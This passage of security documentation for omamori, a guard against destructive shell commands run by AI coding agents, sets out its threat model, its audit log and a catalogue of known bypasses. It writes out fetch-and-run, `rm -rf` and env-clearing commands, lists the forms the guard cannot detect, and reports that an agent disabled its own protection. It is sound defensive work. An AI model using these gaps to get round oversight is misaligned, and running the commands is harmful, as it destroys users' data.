The shape catalogue is intentionally narrow in v0.9.6 and several known-good Claude Code tools land in the unknown branch — `NotebookEdit` (`notebook_path`, routed as a file operation since [ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md)), `Task` (`subagent_type`/`prompt`), `TodoWrite` (`todos`), `WebSearch` (`query`), and similar. Operationally:

| Surface | Behavior in v0.9.6 | Honest read |
|---|---|---|
| **Protection** (does the dangerous shape reach the unwrap stack?) | Routes correctly: `command`/`cmd`/`file_path`/`path` always reach the full pipeline regardless of `tool_name` | Effective. The forward-compat fail-open Codex ② A-2 flagged is closed for the dangerous-shape class. |
| **Observability** (`audit unknown` count, `doctor` 30-day line) | Includes legitimate-tool noise from `Task` / `TodoWrite` / `WebSearch` and the like — on every invocation through 1.3.0, once per tool name per day since [ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md) | **Upper bound on adversarial activity, not a lower bound**. A baseline of routine fail-opens is expected. Through 1.3.0 a spike in one tool's count was a signal; with one record per name per day, an unfamiliar tool name is. |
| **Audit schema borrowing** | `target_count` re-used to record `tool_input` top-level key count for `unknown_tool_fail_open` events; `command` field re-used to carry `tool_name` | Downstream analytics that aggregate these columns across action types will see skewed distributions. Use `action == "unknown_tool_fail_open"` as the filter, not field semantics. |
| **stderr dedup** (per the original release-blocker UX wording) | One stderr line per hook-check invocation through 1.3.0; since [ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md) the line and the record come once per tool name per day, through a sentinel under `~/.omamori` — a hook process cannot see a session | A tool used every day leaves one line a day. |

A future omamori release will address these by (1) widening the shape catalogue to cover known legitimate tool fields, (2) adding dedicated audit columns so `unknown_tool_fail_open` events do not borrow `target_count` / `command` semantics, (3) opt-in `strict-mode` so users can fail-closed on unrecognised shapes. (4), session-level stderr dedup, landed as the daily one above.

### Hook Limitations

The unwrap stack is a static analyzer, not a shell interpreter. It cannot detect:
- Obfuscated commands (base64 encoding, hex encoding)
- Variable indirection (`CMD=rm; $CMD -rf /`)
- Commands constructed at runtime by interpreters (`python -c`, `node -e`)
- What a heredoc's body does once its reader runs it; a body is read as commands unless the hook is certain that its reader takes it as data, and one set aside is not checked (what the hook does not look into is listed at the end of Heredoc bodies under [Recursive Unwrap Stack](#recursive-unwrap-stack-v060))
- Encoded payloads decoded at execution time
- **Standalone redirection-dup stdin aliases** (`source /dev/fd/N N<&0` without a pipe): shell redirection creates a synthetic file descriptor that points at stdin, then `source /dev/fd/N` reads from it. Detection would require parsing `N<&0`-style redirections and tracking fd equivalence to `/dev/stdin`. Note that when fd-dup appears after a pipe (e.g. `curl … | bash -c 'source /dev/fd/3' 3<&0`), pipe-to-shell detection catches the `bash` launcher on the pipe RHS regardless of inner fd content — the residual is standalone invocations without a pipe context.
- **GNU env `-S STRING` attack surface is closed by a coarse rule**: any `env -S` invocation on the RHS of a pipe is blocked unconditionally, regardless of STRING contents. The rule covers all known evasion angles (leading `KEY=VAL` assignments, leading env flags `-i`/`-u`/`-C`, trailing argv, `--` terminator, nested `-S`, and the full GNU escape vocabulary `\_`/`\n`/`\t`/`\v`/`\c`/`${VAR}`). This is strictly stronger than the finer-grained `string_head_is_shell` predicate used in earlier PR2 iterations, which repeatedly leaked one angle at a time (Codex Phase 6-A Rounds 1–3). Legitimate `env -S` use is concentrated in shebang lines (`#!/usr/bin/env -S prog args`), which are resolved by the kernel before an omamori hook sees the command — no regression to shebang-based workflows.

## Hook Auto-Sync (v0.4.1+)

After `brew upgrade omamori`, the binary is updated but hook scripts remain at the old version. The shim now detects this on startup and auto-regenerates hooks.

### How it works

1. Hook scripts embed a version comment: `# omamori hook v0.4.1`
2. On each shim invocation, `ensure_hooks_current()` reads the first line of the hook script
3. If the version doesn't match `CARGO_PKG_VERSION`, `regenerate_hooks()` rewrites all hook files
4. After regeneration, versions match — no further checks until the next upgrade

### Safety properties

- **Non-blocking**: Version check reads ~50 bytes; adds < 0.1ms to normal invocations
- **One-time**: Regeneration fires once per upgrade (version match prevents re-triggers)
- **Fail-safe**: If regeneration fails, old hooks continue to function. A fallback command (`omamori install --hooks`) is printed to stderr
- **Atomic writes**: All hook file writes use temp + flush + rename to prevent partial writes

### Residual risk

Custom edits to generated hook scripts are overwritten during regeneration. Hook scripts are treated as generated artifacts, not user-editable files. A managed-block approach (preserving custom sections) may be added in a future version if demand exists.

## Bypass Corpus Testing (v0.4.1+)

omamori maintains a bypass corpus — a set of tests that verify both "what we block" and "what we cannot block." This ensures honesty about the tool's limitations.

### Test coverage by priority

| Priority | Pattern | Verified by |
|----------|---------|-------------|
| P1 | `/bin/rm` + `/usr/bin/rm` path variants | Phase 2 rule tests in `hook_integration.rs` |
| P1 | All 6 detector env vars × 3 unset patterns | Phase 1B `detect_env_var_tampering` tests |
| P2 | `config disable/enable`, `uninstall`, `init --force` | Phase 2 builtin rule tests (`omamori-*-block`) |
| P3 | `bash -c "rm -rf"`, `sudo env bash -c "rm -rf"` | `unwrap::tests::bash_c_*`, `unwrap::tests::chained_wrappers` |
| P3 | Pipe-to-shell (`curl \| bash`) | `unwrap::tests::curl_pipe_bash` |
| P3 | Dynamic generation (`bash -c "$(cmd)"`) | `unwrap::tests::dollar_paren_*` |
| P4 | False positive: `echo "rm -rf"`, `env NODE_ENV=production npm start` | `unwrap::tests::echo_with_dangerous_string`, `unwrap::tests::env_production_start` |
| P4 | `/bin/rmdir` false-positive regression | Phase 2 rule tests (rmdir not matched) |

### Known limitations (KNOWN_LIMIT)

These cover everything omamori does *not* protect against, separated by why. (A) closures that landed in the v0.9.x series, (B) out-of-scope decisions, and (C) structural / parser-level limits the current static-analysis approach cannot bridge without product-level changes. Test source comments use the `KNOWN_LIMIT` label.

#### A. Closed in v0.9.x series

| Attack vector | Closed in | Notes |
|---------------|-----------|-------|
| `export -n CLAUDECODE` | v0.9.2 | Phase 1B token detection. `export -n VARNAME` and `export -nVARNAME` (combined form) blocked alongside `unset` and `env -u`. See `src/engine/hook.rs::detect_env_var_tampering` and `tests/hook_integration.rs` corpus entries `export-n` / `export-n-attached`. |
| `curl URL \| env bash` / `curl URL \| sudo bash` (+ wrapper variants) | v0.9.5 | Pipe-to-shell detection runs before transparent-wrapper unwrapping, covering 7 wrappers (`sudo`, `env`, `nice`, `timeout`, `nohup`, `exec`, `command`) with chained / absolute-path (`/usr/bin/env`, `/bin/sudo`) / stdin-flag (`-s`, `-`, `/dev/stdin`) / option-value (`-O optname`, `-o optname`, `--rcfile FILE`) / grouped-short (`-la argv0`, `-pv`) / `\|&` (stdout+stderr pipe) variants. Info-only flags (`--version`, `--help`, `--dump-strings`, `--dump-po-strings`, `--rpm-requires`, `-D`) and positional script paths remain Allow. See `src/unwrap.rs::tests` prefixed `curl_pipe_*` / `env_*` / `command_*` / `exec_*`. Refs [#170](https://github.com/yottayoshida/omamori/pull/170), #146 P1-1. |
| `curl URL \| env -S 'bash -e'` (split-string form) | v0.9.6 | Coarse-rule closure: any pipe-RHS invocation of `env -S` is blocked unconditionally regardless of STRING contents. Covers leading `KEY=VAL` assignments, leading env flags (`-i`/`-u`/`-C`), trailing argv, `--` terminator, nested `-S`, and the full GNU escape vocabulary (`\_`/`\n`/`\t`/`\v`/`\c`/`${VAR}`). False-positive bound: legitimate `env -S` use is concentrated in shebang lines (`#!/usr/bin/env -S prog args`), resolved by the kernel before an omamori hook sees the command. See `src/unwrap.rs` env-S handling and `tests/hook_integration.rs` corpus entry `pipe-wrapper-evasion-env-dash-s-block`. PR2 ([#184](https://github.com/yottayoshida/omamori/pull/184)) scope 5. |
| `curl URL \| bash -c 'source /dev/stdin'` (shell launcher reading piped payload) | v0.9.6 | Note: the v0.9.5 coarse rule already blocks any bare shell on a pipe RHS as pipe-to-shell (modulo info-only flags / positional script paths listed in the v0.9.5 row). The v0.9.6 scope 6 closure is the **launcher-internal detection** layered on top: an inner `source` or `.` (POSIX dot) builtin reading `/dev/stdin`, `/dev/fd/0`, or `/proc/self/fd/0` is recognised at the launcher boundary as a tested subset of the broader pipe-to-shell policy. The non-pipe common case `bash -c 'source /dev/stdin' < file` (explicit stdin redirect) remains Allow. `eval` / `exec` reading runtime stdin are **not yet** in the launcher-boundary closure — those remain in C below. See `tests/hook_integration.rs` corpus entry `pipe-launcher-source-stdin-block`. PR2 ([#184](https://github.com/yottayoshida/omamori/pull/184)) scope 6. |
| `curl URL \| doas bash` / `curl URL \| pkexec bash` (privilege-escalation wrappers) | v0.9.6 | OpenBSD `doas` and polkit `pkexec` are recognised as transparent elevation wrappers; pipe-RHS `doas bash` / `pkexec bash` block. Legitimate `doas -u user <non-shell-cmd>` remains Allow (FP-pinned). See `tests/hook_integration.rs` corpus entries `pipe-wrapper-evasion-doas-block` / `pipe-wrapper-evasion-pkexec-block`. PR2 ([#184](https://github.com/yottayoshida/omamori/pull/184)) scope 7. |
| Forward-compat fail-open on renamed tools | v0.9.6 | `HookInput::UnknownTool` no longer short-circuit-allows. `tool_input` shape (`command`/`cmd`/`file_path`/`path`/`url`) routes through the full pipeline regardless of `tool_name`; wrong-type fields (e.g. `command: 42`) fail closed. Unrecognised shapes still allow but emit `unknown_tool_fail_open` audit events and a one-line stderr hint per invocation. Refs [#182](https://github.com/yottayoshida/omamori/issues/182). |
| `PATH=/usr/bin:$PATH rm` / `env PATH=/usr/bin rm` (PATH override shim bypass) | v0.10.1 | Phase 1B `detect_path_shim_bypass()` detects inline `PATH=` assignment and `env` grammar variants (`env`, `env -i`, `env -u`, `env --`, `/usr/bin/env`) followed by a `SHIM_COMMANDS` member. Non-shimmed commands (`PATH=/x node script.js`) remain Allow. `export PATH=...` (shell config, no command) remains Allow. See `src/engine/hook.rs::detect_path_shim_bypass`, `tests/hook_integration.rs` corpus entries `path-override-*`. Refs [#227](https://github.com/yottayoshida/omamori/issues/227). |
| `curl URL \| env bash 2>&1` / `\| bash &>> log -s` (redirect-axis bypass on `pipe-to-shell + transparent-wrapper`) | v0.9.8 | The 2-boolean redirect classifier (`is_pure_redirect_op` / `is_concatenated_redirect`) carried in v0.9.5-v0.9.7 could not represent operand arity, so redirect operators with operand (e.g. `&>>` taking a file path) were misclassified as concatenated single-token redirects, letting downstream stdin-signal flags reach as if they were script paths. Replaced by `RedirectToken::{PureWithOperand, Concatenated, NotRedirect}` enum with explicit `token_span()` arity, used uniformly in `unwrap_transparent`, `strip_leading_noise`, and the new arity-aware skip in `classify_shell_args`. Single-digit fd prefixes (`0<`..`9>`, including `2<>file` etc.) handled via `strip_single_fd_digit` reclassification — automatically closes the `2<>` enumeration gap (V-028) surfaced during plan loop. V-027 (proc-sub + transparent wrapper) was already correct (proc-sub guard runs post-`unwrap_transparent`); v0.9.8 fills the test-gap with 9 wrappers × proc-sub regression cases. See `src/unwrap.rs::RedirectToken`, `tests/hook_integration.rs::HOOK_DECISION_CASES` (entries `redirect-axis-*-block` and `v027-proc-sub-*-block`), and `src/unwrap.rs::tests` FN-regression boundary suite. Refs [#212](https://github.com/yottayoshida/omamori/issues/212), #146 P1-1. v0.10.2 systematized the coverage with a 3D matrix (35 integration tests) spanning all 9 transparent wrappers × 5 redirect operators (`2>&1`, `>`, `>>`, `&>`, `<<<`) × compound-operator trailing (`; echo`, `&& echo`) and 8 FP pins for legitimate redirect usage (`git log > file`, `cargo build 2>&1 \| tee`, etc.). The `<<<` here-string operator correctly triggers the stdin-redirect exemption (Allow), confirming the v0.9.8 `segment_has_stdin_redirect` logic. See `tests/hook_integration.rs::HOOK_DECISION_CASES` entries prefixed `redirect-3d-*`. Refs [#219](https://github.com/yottayoshida/omamori/issues/219). |

#### B. Out of scope by design decision

| Attack vector | Decision | Rationale |
|---------------|----------|-----------|
| `python -c "shutil.rmtree(...)"` (interpreter family: `python -c` / `node -e` / `perl -e` / `ruby -e`) | [Decided out of scope per #74](https://github.com/yottayoshida/omamori/issues/74) | Zero real-world incidents in target tools (Claude Code, Cursor, Codex CLI); full-block approach disproportionate to the risk; protocol-level enforcement ([#14](https://github.com/yottayoshida/omamori/issues/14) MCP) is the right layer. |

#### C. Structural limits of static shell-word analysis

These are not closures pending future work — the current static-analysis pipeline cannot reach them without OS-level cooperation, runtime evaluation, or a product-level scope decision.

| Attack vector | Why undetectable |
|---------------|-----------------|
| `sudo rm -rf` (Layer 1 shim only — direct human execution outside AI hook input) | sudo changes PATH before the Layer 1 shim runs; shim is never invoked. AI hook input still reaches Layer 2, where `sudo` is unwrapped as a transparent wrapper — so AI-issued `sudo rm -rf` is detected there (see Hook Coverage). The residual is direct human execution outside hook coverage. (Note: `curl URL \| sudo bash` pipe-RHS is closed — see A above.) |
| `alias rm='/bin/rm'` | Alias/function overrides bypass string matching in hooks |
| `env -i rm -rf` (Layer 1 shim only — direct human execution outside AI hook input) | Clears all env vars including detectors before the Layer 1 shim runs. AI hook input still reaches Layer 2, where `env -i` is unwrapped as a transparent wrapper — so AI-issued `env -i rm -rf` is detected there. The residual is direct human execution outside hook coverage. |
| Obfuscated commands (base64, hex, variable expansion) | Static analysis cannot decode runtime-constructed commands |
| `bash -c "$VAR"` (VAR set earlier in the same shell) | Variable expansion requires runtime evaluation |
| `source /dev/fd/N N<&0` (standalone redirection-dup stdin alias) | Standalone: shell redirection creates a synthetic fd pointing at stdin, then `source /dev/fd/N` reads from it. Detection would require parsing `N<&0`-style redirections and tracking fd equivalence. Note: when used after a pipe (e.g. `curl … \| bash -c 'source /dev/fd/3' 3<&0`), pipe-to-shell detection catches the `bash` launcher on the pipe RHS — the residual is standalone invocations without a pipe context. (Direct `bash -c 'source /dev/stdin'` after a pipe is also closed — see A above.) |
| `curl URL \| source /dev/stdin` / `\| eval ...` (interpreters outside `SHELL_NAMES`, used directly on the pipe RHS) | Current `SHELL_NAMES = [bash, sh, zsh, dash, ksh]` does not include `source`, `eval`, or interpreter families (`python -c`, `perl -e`, `node -e`, `ruby -e`). Pipe-to-shell detection is bound to this list; expanding it has real false-positive risk (`cat data \| python -c 'parse'`) and requires product-level discussion. (Note: when `source` / `eval` are invoked *inside* a shell launcher like `bash -c 'source /dev/stdin'`, that case is closed — see A above.) |

## AI Config Bypass Guard (v0.3.2+)

Real-world testing ([#22](https://github.com/yottayoshida/omamori/issues/22)) showed that AI agents (Gemini CLI) can autonomously discover and use `omamori config disable` to remove protection rules before executing dangerous commands.

### Protection

- `config disable`, `config enable`, `config add`, `uninstall`, and `init --force` are blocked when AI detector env vars are present
- Uses the same detector logic as the PATH shim (`evaluate_detectors()`)
- Hooks also block these commands with the Phase 2 builtin rules `omamori-*-block` (DI-13; Claude Code + Cursor) — except in the shapes listed under [Rules That Never See the `omamori` Command](#rules-that-never-see-the-omamori-command-586)
- **Shell commands that write omamori's files** are blocked when they write them in a position the hook recognises — a redirection, `tee`, `sed -i`, a `cp` or `mv` destination, `touch` and the rest under [What a Shell Write Is](#what-a-shell-write-is-577) ([#577](https://github.com/yottayoshida/omamori/issues/577), [ADR-0021](docs/adr/0021-a-shell-command-is-judged-by-where-it-writes.md)). From v0.10.4, which removed the substring patterns, through 1.4.0 nothing looked at a shell command's write targets. A shell command that names the audit secret, or the directory holding it, is blocked unless it only reads names ([What Names the Audit Secret](#what-names-the-audit-secret-577)).
- **Edit/Write file_path guard** (v0.8.0 #110): AI Edit/Write/MultiEdit/NotebookEdit operations on protected files (config, hooks, audit, `settings.json`, `settings.local.json`, anything under `~/.omamori`) are blocked via `PROTECTED_FILE_PATTERNS` with path normalization and symlink resolution — in Claude Code, and from v0.9.7 through 1.3.0 in no session at all ([#576](https://github.com/yottayoshida/omamori/issues/576))

### Known limitations

| Attack vector | Protected | Notes |
|--------------|-----------|-------|
| `omamori config disable` | Yes — env var guard | All tools with known env vars |
| `omamori uninstall` | Yes — env var guard | All tools with known env vars |
| Direct config.toml editing (Edit/Write) | **Yes** — file_path guard (v0.8.0) | Claude Code PreToolUse, every tool since [ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md) (v0.9.7–1.3.0: not reached, [#576](https://github.com/yottayoshida/omamori/issues/576)). Codex CLI: Bash only (structural limitation) |
| Direct config.toml editing (Bash: sed, echo >>) | **Yes** — shell write guard ([ADR-0021](docs/adr/0021-a-shell-command-is-judged-by-where-it-writes.md)) | Every provider whose shell commands reach the hook. The positions recognised, and the forms that are not, are under [What a Shell Write Is](#what-a-shell-write-is-577). v0.10.4–1.4.0: not recognised ([#577](https://github.com/yottayoshida/omamori/issues/577)) |
| Direct config.toml editing (other tools) | **No** | Codex CLI, Gemini CLI cannot prevent file editing |
| env var unset → config disable | Partially | Hooks block env var unset. Without hooks, this attack succeeds |
| `env -i` → `config disable` / `override disable` in a shape the hook does not match rules against | **No** | A launcher the hook does not look inside — `xargs`, `parallel`, `find -exec`, `env -S`, a `$(…)` or backtick argument, `tcsh -c`, `su -c` ([#593](https://github.com/yottayoshida/omamori/issues/593)); interpreters such as `perl -e` (#74) |
| Unknown AI tool (no env var) | **No** | Guard depends on known env vars |

### What a Shell Write Is (#577)

A shell command is refused when it names one of omamori's own files — the editor tools' protected
list — or a directory above one, in a position where it writes ([ADR-0021](docs/adr/0021-a-shell-command-is-judged-by-where-it-writes.md)). The hook reads the
command; it does not run it.

- **Write positions**: redirection targets outside quotes (`>`, `>>`, `>|`, `>!`, `&>`, `<>`,
  `>&file`, zsh's `&>|`, `>&|` and `>>&|`, with a descriptor or written against the word before);
  the files of `tee`, `sponge`, and in-place `sed` (`-i`, BSD `-I`), `perl` and `yq` (never their
  expressions); the destination of `cp`, `install`, `rsync` and `ditto`, and that destination with
  each source's name; every operand of `mv`, the sources of a hard link (`ln`, `cp -l`) and the
  link itself; `dd of=`; the file options of `curl` (`-o`, `-D`, `-c`, `--trace`) and `wget`
  (`-O`, `-o`, `-a`), bundled or not (`curl -fsSLo FILE`); every operand of `touch`, `truncate`,
  `rm`, `unlink`, `rmdir`, `shred`, `mkdir`, `mkfifo`, `mknod` and `xattr`, and of `chmod`,
  `chown`, `chgrp` and `chflags` after the mode or owner; the start points of a `find` that
  deletes or runs one of these, and its `-fprint` files; the operands of an `xargs` that runs one
  of these. The same inside `bash -c`, a subshell, a `$( … )`, a backquote or a process
  substitution, in each line of a heredoc body that is not set aside as data, and behind the
  wrappers and reserved words the rules see through.
- **Paths**: `~` is expanded outside quotes and `$HOME`/`${HOME}` outside single quotes, as the
  shell does; `{a,b}` braces are expanded. A glob outside quotes is matched against the protected
  paths, a directory above them and the inside of `~/.omamori` and the data directory; when only
  its last component is a pattern, the directory it names is read once to match its names
  (up to 32 directories a command). A relative path is resolved against the hook process's
  directory, the hook input's `cwd` when absolute, each literal `cd` or `pushd` earlier in the
  command, and the literal directory a wrapper runs its command in (`env -C`, `sudo -D`); a
  protected name under any of these is refused, and with none of them known, a relative write is.
- **A directory above**: `mv`, `rm`, `chmod`, `cp` destinations and the rest refuse a directory
  that holds a protected path (`mv ~/.config/omamori x`, `chmod -R 000 ~/.config`), and one whose
  last components begin a protected name wherever it lies (`mv .claude x`, `rm -rf proj/.codex`).
  It is judged where the command runs: the hook input's `cwd`, or the hook's directory when there
  is none; a `cd x &&` moves it to `x`, and a `cd` that may fail adds `x` beside it — refused only
  when it holds one under every place. A `cd` behind a wrapper (`sudo cd x`) moves nothing after
  it, except behind `time` and `command` written by name, which are read as the shell's own.
  `mkdir` and `touch` do not count a directory above, and `mv x ~/` is judged as `~/x`.
- **Order**: a command a rule blocks is reported by that rule, as before. Break-glass lifts a rule,
  not this check.
- **Not reached**: programs and subcommands not listed above (`git checkout`, `npm`, editors),
  interpreters and scripts (`python -c`, `perl -e` without `-i`), `eval`, functions and aliases,
  paths built from variables other than `HOME` or written with escapes (`$'\x2e…'`), targets
  read from standard input (`… | xargs rm` with no literal operand), `curl -O` and `wget` without
  an output option, other options that name a file to write, `sed`'s `w` command, zsh's `**` and
  glob qualifiers, a glob in a directory component that only a listed directory would reveal,
  wrappers the rules do not strip, a link created earlier in the same command (a symbolic link to
  a protected file, then written through), moving or copying a tree that holds protected names
  into a directory that does not exist yet, a `cd` to a glob or an expansion, a `cd` that fails
  before a relative write to a directory above (`cd /nonexistent; rm -rf .config` from `HOME`,
  or `cd x && a || rm -rf .config`),
  and the omamori binary itself.

### What Names the Audit Secret (#577)

Reading the secret is the step before forging a chain that verifies, and readers are unbounded,
so a shell command is judged by whether it names the secret, not by which program it runs
([ADR-0021](docs/adr/0021-a-shell-command-is-judged-by-where-it-writes.md)). Every word of the command — an option's value after `=` and what `<` reads
included, in substitutions and heredoc bodies as above — is compared with the audit secret and
the directory holding it, worked out from the configuration (both spellings when the data
directory is a link), with the paths, bases and `cd` of the section above; a glob is matched
against them. A file elsewhere whose name begins `audit-secret` counts when it exists, so
`grep -rn audit-secret src/` and a commit message that mentions it pass. A command run where the
secret's directory is the current directory counts as well (`cd ~/.local/share/omamori && cat *`).

Commands that only read names are exempt — `ls`, `stat`, `test`, `[`, `[[`, `cd`, `pushd`,
`popd`, `realpath`, `readlink`, `basename`, `dirname`, `du`, `tree`, `eza`, `exa`, `lsd`, and
`fd` and `find` when they run or write nothing, none of them given a file of names to read
(`--fromfile`, `--files0-from`) — when called by that bare name outside a substitution, and only
while nothing in the command could carry their output on to a reader or give the name another
meaning: a pipe or a process substitution anywhere in it (`{ ls -d <secret>; } | xargs cat`), a
redirection to a file other than `/dev/null`, a function or alias defined in it, `hash`,
`coproc`, `mkfifo`, `enable`, or a `PATH=` assignment. An option's value is read after `=`, `@`,
`file:` and a short option's letter (`-d@FILE`), and a `~` after `=` or `:` is expanded as bash
expands it. A directory is compared by its identity as well as its spelling, so a macOS firmlink
spelling of it counts.

**Not reached**: a directory above the one holding the secret (`tar c ~/.local`, as for `Grep`),
paths built from variables other than `HOME` or written with escapes (`$'\x61udit-secret'`), a
path inside a longer word — code handed to an interpreter (`python3 -c "open('…/audit-secret')"`)
— scripts and interpreters that build the path themselves, a glob in a directory component that
only a link would resolve, and a link to the secret file made earlier.

### Design philosophy

DCG (destructive_command_guard) explicitly states that adversarial AI bypass is out of scope. omamori chooses to address this attack surface, acknowledging that complete prevention is impossible in userspace but meaningful risk reduction is achievable through layered defense.

## Context-Aware Evaluation (v0.4.0+)

### Threat Model

Context-aware evaluation introduces dynamic action adjustment based on target paths and git status. This changes the attack surface from "static rules only" to "static rules + contextual overrides."

| Threat | DREAD | Mitigation |
|--------|-------|------------|
| **T2: Symlink downgrade** | 9.0 | A downgrade of `rm` is decided on where `rm` acts: for every operand, both the entry itself (`realpath` of its parent joined with its name) and what it resolves to must qualify. Any resolution failure → no downgrade (fail-close). Other rules (`chmod`, `rsync`, `find`) still downgrade on one regenerable target whose `canonicalize()` succeeds, and `git clean` when every path given to it is regenerable and one of them does — they do not yet get this treatment ([#617](https://github.com/yottayoshida/omamori/issues/617)) |
| **T1: Path traversal** | 8.0 | `protected_paths` matching uses lexical normalization (`.`, `..`, `//`, trailing `/`) — it can only escalate. A downgrade of `rm` does **not**: `..` is resolved by `realpath` after following links, as the kernel does, and `~` is a literal name, as it is to `rm`. Folding `..` first, or expanding `~` from `HOME`, names a path other than the one `rm` removes |
| **T11: Operand mismatch** | 8.0 | An `rm` is downgraded only on the operands its own `getopt` sees: options stop at the first non-option argument, a lone `-`, or a consumed `--`, and every argument after that is an operand. Up to 1.5.0, reading only what follows a `--`, or skipping later arguments that start with `-`, let paths outside a regenerable one through |
| **T10: TOCTOU** | 7.8 | Accepted residual risk. evaluate→execute window minimized. Cannot be eliminated in userspace. The user's temporary directory is a place another of the user's processes can rearrange between the check and `rm`, the same as any directory the user owns |
| **T4: Git status spoofing** | 7.2 | `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, `GIT_COMMON_DIR` removed from git subprocess. The command itself still follows them and its own global options, so when any of these variables or any global option is present the no-changes downgrade is not applied at all |
| **T3: Config poisoning** | 7.0 | AI config bypass guard (v0.3.2) + NEVER_REGENERABLE hardcoded list |

### NEVER_REGENERABLE

The following paths cannot be classified as regenerable regardless of config: `src`, `lib`, `app`, `.git`, `.env`, `.ssh`. If a user adds these to `regenerable_paths`, the pattern is silently ignored and a config load warning is emitted.

### Unresolvable Working Directory (#460)

Relative target paths are resolved against the process's working directory before `protected_paths` is matched. When that directory cannot be resolved — it was deleted out from under the running command — there is no base to resolve against.

`protected_paths` matching walks a contiguous window of path components, so whether the missing base matters depends on the pattern. A single-component entry (`src/`, `.git/` — every entry in the default config) completes its window out of the target's own components and gives the same verdict either way. An entry of two or more components can need the leading part of that window to come from the base: with the real directory it matches, and against the synthetic `/` root that used to stand in for it, it silently does not — so Priority 1 escalation was skipped. That is a fail-*open* for that one rule, and it is the state #175 documented in `process_base_or_root`'s doc comment rather than closed.

Escalation now happens instead of a decision made without the information, and only where the gap exists: the config must carry a `protected_paths` entry whose window is wider than one component, and the target must be relative (an absolute target is never resolved against a base). **An absolute pattern is not exempt** — the dependency runs through the target's resolution rather than the pattern's shape, so `protected_paths = ["/tmp/proj/secret"]` with a real directory of `/tmp/proj` and a relative target `secret` matches, while against the synthetic root the target resolves to `/secret` and cannot contain that window. Two component shapes contribute nothing and are not counted: `.`, which normalization drops so it never appears in a resolved path (keeping `protected_paths = ["."]` at one component), and `..`, which normalization pops rather than emits, so a pattern carrying one matches nothing with or without a base.

Measured against a `2ceade2` build with an unlinked working directory: a `protected_paths = ["some/nested/dir"]` config left the rule's own action in place (no escalation) where this build blocks and names the reason; a single-component config produced byte-identical output on both. The reason string is the same on all three surfaces that print it — the shim's block message, `omamori explain`, and `omamori test` — and `explain` reports the base as unresolved rather than as `/` (its `--json` field is `null`, not `"/"`, so a consumer can tell "resolved to the root" from "there was no base").

This does not extend to downgrades: an `rm` is never downgraded without a base, and any other rule's downgrade requires `canonicalize` to succeed, which a synthetic root generally will not, so an unresolvable directory can only ever suppress a downgrade — never cause one that should not happen.

### User's Temporary Directory (#616, [ADR-0026](docs/adr/0026-a-trash-rule-lets-rm-through-inside-the-user-temp-directory.md))

An `rm` caught by a trash rule is let through as log-only when everything it removes lies below the user's temporary directory — the per-user `/var/folders/<a>/<b>/T` that `mktemp -d` uses. A process started from an agent session keeps the session's detector variables for its whole life, so without this, every cleanup of a `mktemp -d` directory by such a process landed in the Trash.

- The directory is `confstr(_CS_DARWIN_USER_TEMP_DIR)`, used only when its canonical form is exactly `/private/var/folders/<one>/<one>/T`, it is a real directory, and the current user owns it. `/var/folders/<a>` is root's but the directories below it are the user's, so `T` can be replaced by a link; the canonical shape check rejects that. `TMPDIR` is never read — an agent sets it.
- `/private/tmp` is not included: it is shared between users and sessions.
- Only rules whose action is trash are affected. An `rm` rule of the user's own is not, whether it blocks or, with the built-in rule off, moves files.
- **Residual**: a mount point placed inside the temporary directory (a bind mount or a disk image attached there) is removed through by `rm`, which crosses mount points unless given `-x`. Comparing devices would see only the top level, so this is not checked.

### Context Message Accuracy (v0.4.1)

When context evaluation overrides a rule's action, the user-facing message is now generated by `ActionKind::context_message()`, which always matches the actual action. Previously, the original rule's `message` field was preserved, leading to misleading feedback (e.g. "moved to Trash" when the command was actually blocked due to a NEVER_REGENERABLE path).

**Breaking change**: Custom `message` fields on rules are overridden during context evaluation. Security accuracy is prioritized over custom text preservation.

### Residual Risks

| Risk | Reason for acceptance |
|------|----------------------|
| TOCTOU between evaluate and execute | Atomic path-check + delete is impossible in userspace |
| `trash` crate symlink behavior | Upstream dependency; monitor CHANGELOG |
| Unicode normalization differences | macOS HFS+/APFS normalizes to NFD; practical impact is limited |
| AI continuous path generation attempts | No rate limiting; mitigated by hooks |
| Git-aware evaluation trusts `git status` | A `git reset --hard` or `git clean -f` with nothing to lose is not blocked; only the shim asks, the hook stops it either way |

## Safe Defaults

- Missing config → fail-close using built-in default rules
- Broken config parse → fail-close using built-in default rules
- Trash failure → fail-close; omamori refuses to run the original `rm`
- `move-to` failure (any cause) → fail-close; omamori refuses to run the original command
- Blocked destination → rule disabled at config load time
- Sudo/elevated execution detected → block
- Binary crash remains a fail-open risk outside the process boundary

## Config Merge Model (v0.2+)

Built-in rules are always loaded first. User config rules are merged by `name`:
- Matching name → fields are overridden (partial overrides supported; on a built-in rule only `message`, and `action` to `block`)
- New name → added as a new rule (requires `command` + `action`)
- Duplicate names in user config → warning, first occurrence wins

This means users cannot accidentally remove default protection by creating a config file. They can only override or disable specific rules intentionally.

## Internal Subprocess Isolation

The `stash-then-exec` action runs `git stash` as a subprocess. To prevent this internal call from triggering omamori's own protection (via PATH shim), the subprocess environment strips the default detector variables (`CLAUDECODE`, `AI_GUARD`).

## Audit Log (v0.7.0+)

Tamper-evident audit logging. Every command decision is recorded with HMAC integrity and hash-chain continuity.

### Schema

Each JSONL entry contains:

| Field | Description |
|-------|-------------|
| `chain_version` | Chain format version. Currently `2`; existing `1` entries remain valid and are never rewritten (see [Forward-Unknown Chain Versions](#forward-unknown-chain-versions-177) and ADR-0007) |
| `seq` | Monotonic sequence number. What keeps it monotonic is a refusal, not arithmetic: the tail's `seq` is read off disk and the append path never authenticates it, so the next number is derived with a checked increment and `append()` refuses to write when the tail leaves no successor — see [Sequence Numbers at the Representable Limit](#sequence-numbers-at-the-representable-limit-456) |
| `prev_hash` | HMAC of the previous entry (genesis for first entry) |
| `key_id` | Identifier of the HMAC key that produced this entry's `entry_hash`. `"default"` names the store's first key epoch; `"key-N"` names epoch N. Verification resolves the key through this field — see "Key rotation" below |
| `timestamp` | RFC 3339 UTC timestamp |
| `provider` | AI tool that triggered the command |
| `command` | Command name (e.g., `rm`, `git`) |
| `rule_id` | Matched rule name, if any |
| `action` | Rule action (trash, block, passthrough, etc.) |
| `result` | Execution result |
| `target_count` | Number of target arguments |
| `target_hash` | HMAC-SHA256 of target paths (privacy-preserving) |
